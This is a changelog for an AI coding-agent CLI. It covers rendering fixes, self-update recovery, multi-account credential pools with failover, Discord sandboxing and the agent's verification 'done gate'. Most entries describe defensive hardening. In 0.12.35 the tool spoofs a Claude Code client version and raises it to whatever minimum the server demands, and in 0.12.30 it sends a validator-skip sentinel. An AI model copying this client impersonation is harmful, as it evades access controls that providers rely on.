- **GFM table border alignment, narrow wrapping & inline Markdown rendering (`src/tui/components/markdown-table.ts`, `src/tui/components/markdown-text.ts`, `src/tui/components/width.ts`, `src/tui/app.ts`, `src/tui/components/welcome.ts`, `src/util/whats-new.ts`):** Pre-format table cells before `visibleWidth` measurement, skip tables inside fenced code blocks, split `<br>` outside code spans, fit narrow viewports via water-fill column allocation (`fitWidthsWaterFill`) and multi-line `wrapCells`, mask inline backtick spans linearly before emphasis/link styling, preserve `snake_case` in `stripMarkdown`, pass box-drawn tables through `renderMarkdownBlock` without word-wrap corruption, add `wrapTextWordAware`, and strip raw `CHANGELOG.md` inline markers in `What's New` banners.

## [0.12.51] - 2026-11-17
_Sanitize stale local-tarball lockfiles in isolated global updates and rewrite messenger runtime manifests on CDN tarball fallback._

### Fixed
- **Stale local-tarball lockfile & tarball spec fix (`src/util/isolated-install.ts`):** Strip vanished local `.tgz`/path entries from `~/.jeo/global/package.json` and `bun.lock` before staging, drop stale `bun.lock` before fallback retries, and pass `jeo-code@<url>?cb=...` so Bun extracts without `ENOENT`.
- **Messenger runtime manifest tarball fallback (`src/messenger/runtime.ts`):** When `bun install` fails on a fresh release, rewrite `<profile>/runtime/<version>/package.json` to the cache-busted `.tgz?cb=` URL and remove `bun.lock` before running `bun install`, preventing Bun from re-fetching the negative-cached bare tarball URL.

## [0.12.50] - 2026-11-17
_Add cache-busted registry metadata lookup and canonical tarball fallback so `jeo update` and `jeo messenger update` recover from post-publish npm CDN 404s._

### Fixed
- **Post-publish CDN 404 recovery in `jeo update` (`src/commands/update.ts`, `src/util/isolated-install.ts`):** Append cache-busting query and `Cache-Control: no-cache` headers in `defaultDeps.fetchJson` for npm registry lookups, add `canonicalTarballUrl` with strict semver validation, and retry `runIsolatedBunUpdate` (and `npm-global` installs) via cache-busted `.tgz?cb=` URLs when abbreviated packument or bare tarball endpoints transiently 404 right after publishing.
- **Messenger runtime provisioning fallback (`src/messenger/runtime.ts`):** Pass the pinned `version` into `installWithBun` and retry with `--force --no-cache` and a cache-busted `.tgz?cb=` `bun add` when provisioning `<profile>/runtime/<version>` immediately after a release.

## [0.12.49] - 2026-11-17
_Jeopi-inspired hierarchical subagent TUI panel, linear-time terminal/secret sanitization, thinking-stream throttling, and bounded memory retention._

### Changed
- **Hierarchical subagent TUI & history readability (`src/tui/app.ts`, `src/commands/launch/stream.ts`):** Render live subagent assignments with `└─` active tool/step/thinking sub-rows, step/tool/elapsed/short-model metrics, compact narrow/`>3`-worker fallback, and `├─`/`└─` tree branches with run stats in `renderSubagentHistory` and `formatTaskSubEvent`.
- **Speed & memory bounds (`src/agent/task-tool.ts`, `src/tui/app.ts`, `src/tui/components/code-view.ts`, `src/tui/components/width.ts`, `src/tui/components/forge.ts`):** Throttle and deduplicate subagent `onReasoningStream` previews at 200ms with boundary flushes, cap per-run `Steps:` traces to head 20 + circular tail 80 (`<= 100` unclipped), cap live subagent slots (`SUBAGENT_SLOT_CAP = 64`) with per-second panel render caching, skip duplicate `this.stream` retention in inline TTY mode, and add clean-ASCII/UTF-16 fast paths in `sanitizeForTerminal` and `sanitizeForFrame`.

### Fixed
- **Terminal escape & secret-redaction hardening (`src/tui/components/code-view.ts`, `src/tui/components/width.ts`, `src/tui/components/forge.ts`, `src/commands/launch/stream.ts`, `src/tui/app.ts`):** Strip 7-bit/8-bit C1 CSI/OSC sequences (including mixed `\x07`/`\x1b\\`/`\x9c` terminators), non-SGR private CSI sequences, OSC 2 pane-title breakouts, and lone UTF-16 surrogates in `O(n)` time, and replace backtracking secret regexes with linear-time key/value/JSON/Bearer scanners that redact unclosed and escape-split secrets while preserving LLM token usage metrics (`input_tokens`, `output_tokens`, `max_tokens`, `token_count`, etc.).

## [0.12.48] - 2026-11-16
_Expand Discord session read exploration across sibling/parent/global roots while preserving private-path and write boundaries._

### Added
- **Configurable Discord read roots & global read access (`src/messenger/types.ts`, `src/messenger/config.ts`, `src/messenger/discord-setup.ts`, `src/commands/messenger.ts`):** Added `readRoots` (`--read-root`) and `platforms.discord.readAccess` (`"workspace" | "global"`, `--read-access`) so Discord sessions can explore sibling repositories such as `../jeopi`, parent directories, and global toolchain roots.
- **Thread-level `/grant` & `/sandbox grant` controls (`src/messenger/host-actions.ts`, `src/messenger/gateway.ts`, `src/agent/sandbox/control.ts`):** Added `/grant <path|global|list|revoke>` for Discord host sessions and `/sandbox grant <path> [ro|rw]` (plus `/grant` forwarding) for sandbox sessions.

### Fixed
- **Sandbox & host-read boundary hardening (`src/commands/launch.ts`, `src/agent/sandbox/native.ts`, `src/messenger/host-actions.ts`):** Wired `readRoots` / `readAccess` into native `readOnlyRoots` and non-overlapping Docker `ro` grants, moved Seatbelt/bwrap `privatePaths` denial after `readOnlyRoots` allows, and enabled approval-free read-only tools and `git -C` / `READ_COMMANDS` in granted roots while keeping `privateRoots` denied and external writes approval-gated.


## [0.12.47] - 2026-11-16
_Fix incremental import cleanup, Unicode/Korean FTS5 search, and legacy .jeo/db auto-indexing in jeo-mem._

### Fixed
- **Incremental import edge cleanup (`packages/jeo-mem/src/indexer.ts`):** Delete prior `code_imports` rows when re-indexing modified files and ignore `.jeopi`/`target` directories, eliminating duplicate and phantom import edges.
- **Unicode/Korean & camelCase FTS5 search (`packages/jeo-mem/src/query.ts`):** Order grouped caller/callee edges by `MIN(e.conf)` and expand `ftsQuery` with Unicode `\p{L}\p{N}` tokenization and camelCase splitting.
- **Legacy `.jeo/db/jeo.db` auto-indexing & handle safety (`src/agent/jeox-tool.ts`, `packages/jeo-mem/src/cli.ts`):** Trigger auto-indexing whenever `code_files` is empty (`stats(db).files === 0`), preserve cached DB handles across rebuilds, and close CLI SQLite connections cleanly.


## [0.12.46] - 2026-11-16
_Package jeo-mem code graph engine directly in npm tarball without workspace protocol dependency._

### Fixed
- **npm packaging (`package.json`, `src/agent/jeox-tool.ts`):** Included `packages/jeo-mem/src` in `files` and switched tool import to relative path, removing `workspace:*` dependency so the published npm package installs standalone on any package manager without unresolved workspace protocols.


## [0.12.45] - 2026-11-16
_Add local code graph and FTS5 BM25 search database (`jeo-mem`) with first-class `jeox` agent tool._

### Added
- **Local code graph & search engine (`packages/jeo-mem/`):** Full TypeScript AST-based symbol extractor, import-aware multi-hop edge resolution, FTS5 BM25 search across code symbols and markdown documents, reverse dependency closure (`impact`), and MCP server implementing the shared SCHEMA.md v1 contract.
- **First-class `jeox` agent tool (`src/agent/jeox-tool.ts`, `src/agent/engine.ts`, `src/agent/tool-schemas.ts`):** Registered `jeox` tool in `DEFAULT_TOOLS` and `READONLY_TOOL_NAMES` with per-cwd DB connection caching and auto-indexing on first use.


## [0.12.44] - 2026-11-15
_Jeopi-aligned one-shot draft restore, Antigravity quota pattern matching, and subagent card rendering._

### Fixed
- **One-shot session draft consumption (`src/agent/session.ts`, `src/commands/launch.ts`):** `consumeSessionDraft` atomically reads and clears the unsent input draft in the session JSONL header during `/resume`, matching Jeopi's single-use semantics so restored drafts never linger across subsequent launches.
- **Antigravity quota limit detection (`src/util/retry.ts`):** `USAGE_LIMIT_PATTERN` now recognizes Google Antigravity/Cloud Code Assist quota exhaustion strings (`quota reached`, `quota will reset`, `exhausted your capacity`), preventing useless retry loops on `RESOURCE_EXHAUSTED` (HTTP 429) errors and failing fast to account rotation.
- **Subagent card multi-line formatting (`src/tui/app.ts`):** `appendSubagentCard` now splits multi-line subagent details into structured lines for `formatForgeBox`, keeping card borders intact.


## [0.12.43] - 2026-11-14
_Fix Antigravity/Gemini HTTP 400 INVALID_ARGUMENT on JSON Schema keywords like exclusiveMinimum._

### Fixed
- **Antigravity/Gemini tool schema sanitization (`src/agent/tool-schemas.ts`):** `sanitizeGeminiToolParameters` now enforces Google's `Schema` proto allowlist across nested `properties`, `items`, and `anyOf`/`oneOf` branches—stripping unsupported JSON Schema keywords (`exclusiveMinimum`, `exclusiveMaximum`, `additionalProperties`, `$schema`, `$defs`, `default`, `examples`, `title`, `const`, etc.), mapping numeric `exclusiveMinimum`/`exclusiveMaximum` to `minimum`/`maximum`, normalizing `type: [T, "null"]` and `[T, { type: "null" }]` unions to `nullable: true`, and converting `const`/`oneOf` cleanly.


## [0.12.42] - 2026-11-14
_Complete multi-account login pool support across /provider login, /provider key, and jeo setup._

### Fixed
- **Pool-preserving onboarding (`src/commands/launch.ts`, `src/commands/setup.ts`, `src/tui/components/autocomplete.ts`):** `/provider key`, `/provider login` (for subscription/plan tokens and OAuth), and `jeo setup` (token paste and API key modes) now append new accounts/keys into the provider's rotation pool by default (`--replace` opts into replacing) instead of overwriting the existing credential, and autocomplete for `/provider`, `/login`, and `/logout` now includes `kimi` and `pool`.


## [0.12.41] - 2026-11-14
_Isolated jeo-code Bun self-update and Windows Bun install/update support._

### Changed
- **Isolated `jeo update` & `install.sh` (`src/util/isolated-install.ts`, `src/commands/update.ts`, `scripts/install.sh`, `scripts/uninstall.sh`):** `jeo-code` now stages and updates inside its own dedicated global directory (`~/.jeo/global`, `%USERPROFILE%\.jeo\global` on Windows) and atomically updates `~/.bun/bin/jeo` (`jeo.exe` on Windows) without touching Bun's shared `~/.bun/install/global` directory or sibling tools such as `jeopi`.

### Added
- **Windows Bun installer & updater (`scripts/install.ps1`, `scripts/uninstall.ps1`, `src/util/isolated-install.ts`):** added PowerShell install/uninstall scripts with automatic Bun setup and safe `.exe` shim rotation (`.jeo-bak.<pid>` rename/rollback/sweep) so `jeo update` works natively on Windows via Bun.


## [0.12.40] - 2026-11-14
_Multi-account login pool with circular rate-limit and usage-limit failover._

### Added
- **Multi-account login pool (`src/auth/storage.ts`, `src/ai/model-manager.ts`):** `config.oauth.<provider>` now accepts a single credential or an array of credentials (`OAuthPoolEntry`), and `config.providerPools.<provider>` stores additional API keys/subscription tokens alongside `config.providers.<provider>`. Logging in with `jeo auth login <provider>` (or `/login <provider>`) upserts accounts into the provider's pool by account identity (`email` / `accountId` / `projectId` / token hash) without overwriting sibling accounts (`--replace` resets the pool to a single account).
- **Circular account failover on rate/usage limits:** when an active account hits a usage/quota limit, HTTP 429 rate limit, HTTP 402 billing block, or HTTP 401/403 credential rejection (after attempting a single-slot OAuth token refresh), `ModelManager.call` and `ModelManager.stream` mark that account's slot on cooldown (`retry-after` or class-specific backoff) and immediately rotate circularly (`1 → 2 → … → N → 1`) to the next unblocked account in the pool without burning backoff delay. Streaming fails over only before the first chunk is yielded, never replaying partial output.
- **Pool inspection and rotation commands (`src/commands/auth.ts`, `src/commands/launch.ts`):** added `jeo auth pool [list|add|remove|use|next|reset]`, `jeo auth rotate <provider>`, `jeo auth use <provider> <index|email|next>`, `jeo auth reset-cooldown [provider]`, per-account `jeo auth logout <provider> [index|email]`, and REPL `/auth` and `/provider pool` commands.


## [0.12.39] - 2026-11-13
_Discord setup, gateway session recovery, and host action authorization fixes._

### Fixed
- Verify Discord gateway sessions and retained channel access before replacing setup credentials or configuration.
- Improve Discord gateway session recovery and transport handling.
- Fail closed on host action paths that cannot be verified within the authorized workspace.
- Discord host workers deny `ast_grep`, `ast_edit`, `lsp`, and `lsp_rename` because their cross-file access cannot be contained reliably.


## [0.12.38] - 2026-11-13
_Local cancellation, subagent reliability, bounded async observation, and manual installed-artifact verification._

### Fixed
- Local filesystem mutations and `bash` honor cancellation at execution boundaries; operations already committed retain their mutation evidence rather than implying rollback.
- Detached single tasks accept `detached: true` or `detached: "true"`, reject detached fan-out, cap unsettled runs at four, and return stable plain-text IDs. Pause or cancellation does not release capacity before the runner settles.
- Local monitors accept a finite positive `timeout` in seconds, bound queued untrusted observations, and sanitize durable TUI events. Sandbox guest push observation and lifecycle forwarding remain unsupported at baseline; no privileged RPC is added.
- Reject malformed fan-out requests while preserving shared context for valid child tasks.
- Subagent await respects caller cancellation and rejects unknown IDs; ambiguous `id` plus `ids` targets are rejected rather than risking unintended cancel-all, while exact registry-issued custom IDs are accepted.
- Broadcast eval steering to active children and restore undelivered messages when cancellation interrupts delivery.

### Changed
- Restore the manual `release-verify` workflow with an exact 40-hex-character commit SHA and read-only repository permissions. It verifies an independently installed packed package and runs the installed executable through the tmux battery; it does not publish a release.


## [0.12.37] - 2026-11-13
_Opt-in Discord host workers with retained per-thread Git worktrees and exact-action approvals._

### Added
- **Discord host mode (explicit opt-in):** `jeo messenger setup --config <file> --worker-mode host --project <existing-committed-Git-project>` sets `platforms.discord.workerMode: "host"` for that profile. Threads retain independent histories, stable sessions, worker processes, cwd, and linked worktrees/branches initially created from committed `HEAD`, without touching the original checkout's staged, unstaged or untracked changes. Non-Git and unborn repositories fail without initialization or copying; there is no automatic merge, push or worktree deletion.
- **Authenticated thread controls and approvals:** standalone `/session status`, `/cwd [existing-Git-path]`, `/cancel`, `/approve <requestId>` and `/deny <requestId>` control only the originating thread. Ordinary edits, tests and builds run automatically within the existing tool allowlist; explicit deletion, package installation, push, deployment, upload and system changes require one-use exact-action approval in the same thread.
- **Retained lifecycle state:** archive/delete cancels only that thread's work while preserving history and worktrees; unarchive waits for the next allowed message before starting a worker. Restart after confirmed cleanup reuses state without replaying admitted messages; an unverified previous owner blocks recovery rather than claiming cleanup succeeded.

### Security
- Host mode requires a non-root POSIX account and runs as the bot's OS user with local CLI trust, **not OS isolation**; Windows and root are rejected. Trusted script internals are not fully classified or OS-contained, and universal crash cleanup is not guaranteed. Existing live profiles require explicit opt-in; default/native sandbox and non-Discord behavior remain unchanged.

### Changed
- Remove external-project references from the multilingual README guides and implementation comments without changing existing session-import compatibility.

### Fixed
- Discord host authorization fails closed when path canonicalization cannot verify an existing filesystem entry, including Bun 1.3.14's literal-backslash symlink case. Genuinely missing worktree output files remain eligible for ordinary write authorization.
- Resume menus restore complete conversation lines and editable drafts without moving the cursor to the start. Selecting another transcript in a sandboxed TUI closes the old session scope before creating a fresh sandbox, so input continues without reusing earlier access grants.

## [0.12.36] - 2026-11-13
_Compact pasted input and reliable subagents with lower paste-capture overhead._

### Changed
- Pasted TUI text is displayed as `[Paste #N, L lines, C cols]`, and attached images as `#image01`, `#image02`, without rendering image pixels. Submission keeps the underlying text and selected image payloads; terminal-control escapes retain the existing paste sanitation policy.
- Accumulate bracketed paste bodies in chunk-sized spans instead of per-character strings, reducing temporary allocation and capture latency. Reproduce measurements with `bun scripts/benchmark-compact-paste.ts`.

### Fixed
- Include paused subagents in session-wide cancellation, reject terminal-state resume without creating phantom workers, and report paused or cancelled-but-unsettled work accurately during bounded waits.
- Preserve independent fanout results and error-only child reports when another child fails during setup or reporting. Invalid explicit subagent targets no longer broaden into cancel-all operations.

## [0.12.35] - 2026-11-11
_Docker-free Discord: every conversation runs in its own native OS sandbox, and ending the session ends every process it started._

### Added
- **Native session sandbox for Discord** (`src/agent/sandbox/native.ts`) — with no `sandbox` block a Discord conversation now runs in the operating system's own sandbox (macOS Seatbelt, Linux bubblewrap), with no Docker and no image to prepare. Each conversation (thread or DM) gets its own worker and its own sandbox. Existing Docker blocks keep working untouched.
- **Every process a session starts dies with it.** Ending a session (deleted, ended, worker exit, gateway stop) kills all of its processes, including daemons that detached themselves (`setsid`, double fork) and were re-parented to launchd, and reports success only after a fresh scan finds no member left. On macOS the kernel names the members (a Seatbelt sandbox is inherited across fork, exec and setsid; each session's profile allows one unique mach service name, checked with libsandbox `sandbox_check`, with a canary against permissive third-party profiles); a launch that cannot prove this fails closed. On Linux the bubblewrap PID namespace dies with its init.
- **Crash-safe reaping.** `reapOrphanedNativeProcesses()` kills the processes of sessions whose owning host died without cleanup (killed worker, crashed gateway) and removes their scratch; it runs at messenger start, at worker start, and when a worker exits without acknowledging shutdown. A live owner's session is never touched.
- **Global skills in sandboxed sessions.** Conversation workers follow the globally installed skill catalog (no more `--no-skills`); skill support files are exposed only through an explicit `sandboxSkillAssets` file allowlist in `~/.jeo/config.json`, read through descriptor-relative no-follow opens and re-verified against the authorized path after the read.

### Changed
- `jeo messenger setup` no longer asks for a Docker image or limits; a valid existing `sandbox` block is preserved as is.
- Global hooks run inside the session sandbox instead of on the host; one that needs paths outside the approved roots fails there rather than escaping.
- Invalid global config now fails closed (no silent fallback to defaults that would drop the sandbox), and the sandbox schema accepts `{ "backend": "native" }`.

### Fixed
- **Anthropic OAuth: newer models (e.g. `claude-fable-5-2`) rejected with HTTP 400 `claude_code_version_too_old`** (`src/ai/claude-code-version.ts`, `src/ai/providers/anthropic.ts`, `src/agent/web-search.ts`) — the advertised Claude Code version was a stale constant (`2.1.289`) duplicated in two files. It is now a single module: baseline bumped to `2.1.322`, the locally installed `claude --version` is used when newer, `JEO_CLAUDE_CODE_VERSION` overrides everything, and on a `claude_code_version_too_old` 400 the provider raises the advertised version to the server's stated minimum and re-sends once — so future gates no longer need a jeo release.

## [0.12.33] - 2026-11-10

### Fixed
- Discover account-supported OAuth models before rejecting new OpenAI and Kimi model IDs, and isolate cached Kimi models by credential.
- Respect configured provider endpoints when discovering and selecting models, including keyless custom hosts and Discord sessions.

## [0.12.32] - 2026-11-08
_Refresh the embedded sandbox runtime for npm consumers._

### Fixed
- Rebuild the packaged sandbox worker source from the current runtime sources so published sandbox behavior stays aligned with the CLI.

## [0.12.31] - 2026-11-08
_LM Studio local provider & tmux recovery polish, Slack/Telegram integration documentation parity, and Tier 2 source-bound recovery, AST structural read summaries, and credential-free status DTO._

### Added
- **Source-bound workflow contract & recovery (`jeo state [skill] recovery [--json]`)** (`src/agent/state.ts`, `src/commands/state.ts`, `src/commands/deep-interview.ts`, `src/commands/ralplan.ts`, `src/commands/approve.ts`, `src/commands/team.ts`, `src/commands/ultragoal.ts`) — persists deterministic `contract_id`, `source_hash`, `source_paths`, `accepted_scope`, `non_goals`, `unresolved_criteria`, and `next_action` across workflow phases, and detects workspace source drift (`source_drift` / `source_drift_reason`) on recovery.
- **TypeScript AST structural read summaries** (`src/agent/structural-read.ts`, `src/agent/tools.ts`, `src/agent/tool-schemas.ts`) — `read` tool supports `summary: true` (or `lineRange: "summary"`) on `.ts`/`.tsx`/`.mts`/`.cts` files, returning top-level declarations, signatures, line ranges (`[Lstart-Lend]`), and `1:hash` anchors without dumping full implementation bodies.
- **Credential-free status DTO (`jeo status [--json] [--session <id>]`)** (`src/commands/status.ts`, `src/cli/runner.ts`) — exposes workspace, provider auth readiness, sanitized session summaries, source-bound workflow recovery state, active goal verdict, and notification daemon status while strictly stripping API keys, OAuth tokens, and raw transcripts.
- **LM Studio local provider support & setup/doctor integration** (`src/commands/doctor.ts`, `src/commands/setup-helpers.ts`, `src/commands/setup.ts`, `src/tui/components/config-panel.ts`, `src/mcp/tools.ts`) — adds `lmstudio` connectivity probing, setup onboarding, config panel status, and MCP state schema support.

### Fixed
- **tmux session exit diagnostics & one-shot `/model` slash handling** (`src/commands/launch/tmux.ts`, `src/commands/launch.ts`) — chains `remain-on-exit failed` on `new-session` so early crash output remains visible, and handles one-shot `/model` slash invocations cleanly.

### Documentation
- **Slack Socket Mode & Telegram full-capability session endpoint guides** (`docs/integrations/slack.md`, `docs/integrations/telegram.md`, `docs/gajae-aside-integration-research.md`, `README.md`, `README.ko.md`) — documents Slack Socket Mode security/review verification and clarifies `SessionNotifyEndpoint` as a full capability mirror.

## [0.12.30] - 2026-11-07

### Fixed
- **Antigravity multi-turn tool calling preserves thought signatures to prevent HTTP 400 errors** - Google Cloud Code Assist / Antigravity strictly enforces `thoughtSignature` on `functionCall` parts for Gemini 2.5 and Gemini 3 models (previously failing with `HTTP 400: Function call is missing a thought_signature in functionCall parts`). The Antigravity adapter now captures authentic thought signatures during streaming chunks, replays them on the first `functionCall` part of subsequent turns, falls back to the official Google sentinel `skip_thought_signature_validator` when synthetic or un-signed calls are replayed, and guards requests with `fetchWithArtifactFailSafe` to retry with stripped artifacts should signature verification fail.

## [0.12.29] - 2026-11-07

### Fixed
- **Native multi-turn tool calling survives provider-side validation and malformed calls recover** - the Antigravity (CCA) adapter now serializes native `functionCall` / `functionResponse` parts across assistant-to-tool turns (pairing each tool result with the preceding call) instead of flattening them into prose text, and Gemini tool declarations are sanitized before send; the task runner detects `finishReason=MALFORMED_FUNCTION_CALL` / "malformed function call" and switches to an equivalent fallback model instead of ending the turn, the retry layer treats that failure as retryable, and the launch done-gate classifies it as a produced response.

## [0.12.28] - 2026-11-07

### Fixed
- **A successful `bun install -g` on Windows no longer reports "Failed to install update."** - `runInstall` treated an unreadable active version (`jeo --version` returning null) exactly like a positively stale binary, so it burned the `--force` retry and failed a landed install. A null is now trusted as success (only a real older version string retries/fails), and `readActiveVersion` retries the `jeo.exe` and `cmd /c` spellings on win32, which a bare `["jeo", ...]` spawn often cannot resolve.

## [0.12.27] - 2026-11-06

### Fixed
- **A stale managed container no longer blocks every sandbox launch** - `validateManagedRoots` inspects every labelled container, including exited ones, and canonicalized each bind source. A leaked container whose temp workspace had been deleted made `realpath` throw `ENOENT`, so every later launch failed with that opaque error. A vanished source (`ENOENT`, `ENOTDIR`) now resolves through its nearest existing ancestor (lexically for `ENOTDIR`) for the overlap check, which stays enforced; `EACCES`, `ELOOP` and invalid metadata still fail closed.
- **An unlistable directory or an unhashable fresh file no longer makes the whole workspace snapshot inconclusive** - a non-root directory that cannot be listed is recorded as `u:<rel>:<mode>:<ctimeNs>:<ino>` and its children skipped (a `chmod` or any entry change in it still flips the digest); a fresh file over the racy byte caps, unopenable or changed while read is recorded by its stat fingerprint plus `:x`. Both count in the new `degraded` field. An unreadable root and the entry and time caps still fail the snapshot. Residual risk, documented in the header: rewriting an existing child's content inside a write-only directory with no `chmod` and no entry change is not detected.

### Changed
- **The done gate recognizes far more real verification commands** - `parseVerifier` accepts `bash -c`, `time`, quoted arguments, `cd "x y" &&`, package-manager flags (`pnpm -r`, `--filter`, `--prefix`, `--cwd`, `yarn workspace`), `make ci|verify`, gradle, mvn, dotnet, rspec, phpunit, playwright and the silent linters ruff, mypy, flake8, golangci-lint, staticcheck, `prettier --check` and `cargo fmt --check`. Direct forms are trusted on tool success. Weak forms whose exit status is not the verifier's own (`| tail`, bare `| tee`, `|| true`, `; echo x`, `set -e;`, `cd x;`, a subshell) count only for test runners, and only with a positive pass summary, no failure marker anywhere in the output and the trailing `echo` text discounted. `make`, `mvn`, `gradle`, `rake` and `dotnet` accept only allow-listed targets, so `make ci deploy` is not a verifier. A direct run that reports zero tests (`0 pass`, `# pass 0`, `Tests run: 0`, `collected 0 items`) is no longer evidence.
- **A shell call from a shared scratch directory is bracketed on the project it works in** - from `$HOME`, `/` or a system temp dir, `cd <project> && sed -i ...`, or a `cwd`/`subdir` argument naming a project, is measured on the project root (the outermost directory with a `.git`, `package.json`, `Cargo.toml`, ... marker below any scratch root, so `cd app/pkg && echo x > ../src/a.ts` measures `app`) instead of being skipped, so a real unverified edit made that way blocks `done`. If that root cannot be measured BEFORE the call (over the entry or time cap), the call is skipped with one notice, as before, so a big or busy directory such as `/opt/homebrew` never blocks a read-only turn; if it is measurable before but not after, the call counts as a change. Unmeasured by design: a project over the 50k-entry cap (or one inflated earlier in the turn by a call that was not bracketed, such as a recognized `make build`), and a small project nested under a larger marker root. The transcript records `workspace.target` (relative to the cwd, `<outside cwd>` otherwise).

## [0.12.26] - 2026-11-06

### Fixed
- **A read-only turn is no longer sent through three full-history retries by an unrelated writer** - the done gate counts a `bash` call as a file change when the workspace digest differs before and after it. In a shared directory (`/tmp`) a daemon heartbeat rewritten every 60 s during a 120 s `find /` flipped that digest, so a turn of `pwd`/`jeo-skill doctor` ended `UNVERIFIED` after three correction rounds (226k input tokens for `sleep 70`; the same prompt in an empty directory cost 32k). Three changes: (1) when the cwd *is* a shared scratch root (`$HOME`, `/`, a system temp dir) `bash` and `computer` calls are no longer snapshot-bracketed - the diff there cannot be attributed to one call and no project verifier exists - with one notice and `workspace: { mutation: false, skipped: "scratch" }` on the result; built-in `write`/`edit` and project directories nested inside a scratch root stay gated; (2) evidence that comes only from a shell/computer bracket ("shell-only": no built-in mutator, debug, monitor or job ran) earns one correction instead of three, counted apart from todo/hook nudges, and launch's `onBeforeDone` restatement of the gate (`MUTATION_NUDGE_PREFIX`) no longer disables that cap; (3) a passing verification now also resets the definite-mutation evidence, so a later unrelated write is judged as shell-only again. Re-run with an unrelated writer in a nested project dir: one correction, 47.8k tokens.

### Changed
- **The done gate names the paths a shell call changed** - a snapshot mismatch is diffed per path (`snapshotChangedPaths`, `formatSnapshotChange`; the snapshot now keeps a relative-path to fingerprint map, digest arithmetic unchanged) and the unverified / stale-verification messages say `the host saw these paths change: modified heartbeat.json`, so the user and model can tell the command's writes from someone else's. The note no longer suggests that replying "read-only" can clear the gate - only a passing verification does - and `workspace snapshot inconclusive` notices and `done deferred` counters show the effective limit (`1/1`).
- **Transcripts record the workspace evidence** - each bash/computer tool result persists `workspace: { mutation, changed?, inconclusive?, skipped? }` in the session (never sent to a provider), so a rejected completion can be audited from the transcript; before, 1,221 sessions could not show which call latched the mutation flag.
- `formatRejectedCompletion` pluralizes (`after 1 correction.`).

## [0.12.25] - 2026-11-06

### Changed
- **`jeo update` no longer special-cases another tool** - the `shared global unchanged: N packages (...)` line used to list `jeopi-cli` first; it now lists every other package in plain ascending order, at most three shown.

## [0.12.24] - 2026-11-06

### Added
- **`jeo doctor` hooks section** - a read-only `[hooks]` line (and `hooks` in `--json`) shows the global `hooks.enabled` state, the user registry and the project `.jeo/hooks.json` as written (valid and invalid entry counts, unreadable or `enabled: false` files) and what runs right now per event. Installers write these files and an unrunnable entry is dropped silently, so this is where to see why a hook is idle. It never affects `ready` or `--strict`, and prints nothing when no hook is configured and nothing is wrong.

### Fixed
- **A one-shot task now ranks the skills the system prompt advertises** - `jeo launch "<task>"` never passed the task to `skillsPromptSection`, so its relevance sort did not run and the ~40 visible skills (of 780+ installed) were whatever the directory listing returned first. The task now reaches it; matching is Unicode-aware (Korean, Japanese and Chinese words were dropped by the ASCII-only tokenizer); and a skill's description counts, at most +8, always below an exact name (+20) or name part (+10) match. Interactive sessions have no task at boot and are unchanged - per-prompt routing there stays with `pre-prompt` hooks.

### Changed
- **The done gate names an unmeasured shell call** - when the workspace snapshot around a bash/computer call is inconclusive (entry cap, time cap, or an error such as an unreadable subdirectory), the call is still counted as a possible file change (unchanged, deliberate), but the engine now emits one `workspace snapshot inconclusive (<reason>)` notice per distinct reason and the unverified / stale-verification message appends it. Before, a read-only `pwd` in such a directory ended `UNVERIFIED` after three correction rounds with only "You modified files this turn".

## [0.12.23] - 2026-11-06

### Added
- **`pre-prompt` and `turn-end` hook events** - `pre-prompt` runs once per typed prompt before the model sees it (Claude `UserPromptSubmit`): stdout text, or JSON `hookSpecificOutput.additionalContext` / `additionalContext` / `context`, is appended to the prompt message as a `[pre-prompt hook context]` block; the prompt card, history title and turn-end payload keep the user's own words. `turn-end` runs once per finished turn (Claude `Stop`) with `prompt`, `response` (also `last_assistant_message` / `assistant_output`), `done`, `steps` and `model`. Both are advisory (non-zero exit, timeout or abort prints a notice, never blocks; default timeouts 10 s / 30 s), skipped for `$skill` runs and messenger-literal sessions, and an `agy/` model skips `pre-prompt` (the official CLI owns its prompt) but runs `turn-end`.
- **User hook registry `~/.jeo/hooks.json`** - a hooks-only file (same shape as `.jeo/hooks.json`, follows `JEO_CONFIG_DIR`) for tools that install hooks, such as jeo-skills' OpenSpace prompt routing (`route-hooks.py install --host jeo`) and knowledge-pipeline ingesters, kept apart from `config.json` so credentials are never rewritten. It runs without `hooks.enabled: true`, ahead of configured hooks, and survives a project `.jeo/hooks.json` replacing the `config.json` list. Sandboxed sessions skip it. Entries with an unknown event, a missing `run` or a bad `timeoutMs` are dropped instead of failing the whole batch.
- **Structured `pre-tool` decisions** - a `pre-tool` hook that exits 0 may print `{"hookSpecificOutput":{"permissionDecision":"deny"|"ask","permissionDecisionReason":"…"}}` (also `decision: "block"` or `continue: false`) to veto the call; `ask` counts as deny because jeo has no hook approval prompt. `additionalContext` is appended to that tool's result. Plain stdout stays ignored.
- **Claude-protocol payload fields** - every host-session hook payload now carries `hook_event_name`, `session_id` and `cwd`, and tool events add `tool_name` / `tool_input`, beside the existing `event` / `tool` / `args`, so Claude Code and Codex hook scripts run unmodified. Sandboxed hooks keep the previous payload and never see the host `cwd` or session id.

### Changed
- **`hooks.enabled` is now an explicit kill switch** - `"hooks": { "enabled": false }` in `config.json` disables every hook, registry included. Left unset it still disables `config.json` and project hooks (a repo cannot enable its own hooks) but no longer silences the user registry. A project `.jeo/hooks.json` with `"enabled": false` opts that project out of everything.

## [0.12.22] - 2026-11-04

### Fixed
- **`jeo update` never changes other packages in the shared bun global** - before running any installer it checks the shared bun global (`$BUN_INSTALL` or `~/.bun`, `install/global`): if its `package.json` lists dependencies other than `jeo-code` and `bun.lock` is missing or does not cover all of them, the update is refused with exit 1, no file is changed, and the uncovered dependencies are named (`--json`: `installed:false` and an `error` mentioning the lockfile). After the install it compares the installed version of every other top-level dependency with the pre-install state; any difference fails the update and prints `name old -> new` plus the exact `bun install -g name@old` commands (never run). A clean update prints `shared global unchanged: N packages (...)`. `--json` gains `externalChanges` and `preflight` only when a shared global with other packages was inspected.
- **`--allow-unlocked-global`** - skips only the lockfile refusal; the postflight comparison still runs.
- **The npm fallback no longer creates stale second copies** - `npm install -g` is a fallback only when the active `jeo` lies under npm's global root; for a bun-global or unknown install a failed update ends with manual commands instead.

### Added
- **`jeo doctor` shared install section** (human and `--json` `sharedInstall`, read-only, warnings only): `bun.lock` status (missing, incomplete with the uncovered dependencies, or ok), every `jeo` on PATH in PATH order with its version and a stale flag, leftovers (`package.json.*backup*` files and possible orphan packages), and the five largest packages plus the total size within a time and entry cap.
- **`bun run verify:shared-global`** - replays both updaters against an isolated copy of the real global: `jeo update` leaves every other package untouched, `jeopi update` leaves `jeo-code` untouched, and losing `bun.lock` is refused without a single package-manager call.

## [0.12.21] - 2026-11-04
